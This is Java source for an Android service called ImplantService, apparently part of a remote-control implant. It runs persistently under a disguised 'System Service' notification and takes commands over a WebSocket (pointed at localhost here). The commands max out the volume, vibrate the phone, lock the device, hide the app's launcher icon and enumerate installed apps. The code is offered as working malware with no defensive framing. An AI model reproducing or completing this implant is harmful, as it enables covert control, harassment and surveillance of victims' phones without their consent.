package com.sys.service;

import android.app.Notification;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.media.AudioManager;
import android.os.IBinder;
import android.os.Vibrator;
import android.app.admin.DevicePolicyManager;
import android.view.WindowManager;
import android.widget.TextView;
import org.java_websocket.client.WebSocketClient;
import org.java_websocket.handlers.WebSocketClientHandler;
import java.net.URI;

public class ImplantService extends Service {
    private WebSocketClient ws;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForeground(1, buildNotification());
        connectWs();
        return START_STICKY;
    }

    private Notification buildNotification() {
        return new Notification.Builder(this)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_manage)
            .build();
    }

    private void connectWs() {
        try {
            ws = new WebSocketClient(new URI("ws://127.0.0.1:8080/ws")) {
                @Override
                public void onMessage(String message) {
                    handleCommand(message);
                }
            };
            ws.connect();
        } catch (Exception e) {}
    }

    private void handleCommand(String message) {
        try {
            if (message.contains("/sound_max")) {
                AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                am.setStreamVolume(AudioManager.STREAM_MUSIC,
                    am.getStreamMaxVolume(AudioManager.STREAM_MUSIC), 0);
            } else if (message.contains("/vibrate")) {
                Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                if (v != null) v.vibrate(1000);
            } else if (message.contains("/lock")) {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                if (dpm != null) dpm.lockNow();
            } else if (message.contains("/hide")) {
                getPackageManager().setComponentEnabledSetting(
                    new android.content.ComponentName(this, MainActivity.class),
                    android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    android.content.pm.PackageManager.DONT_KILL_APP);
            } else if (message.contains("/apps")) {
                String list = "";
                for (android.content.pm.ApplicationInfo ai : getPackageManager().getInstalledApplications(0)) {
                    list += ai.packageName + "\n";
                }
            }
        } catch (Exception e) {}
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
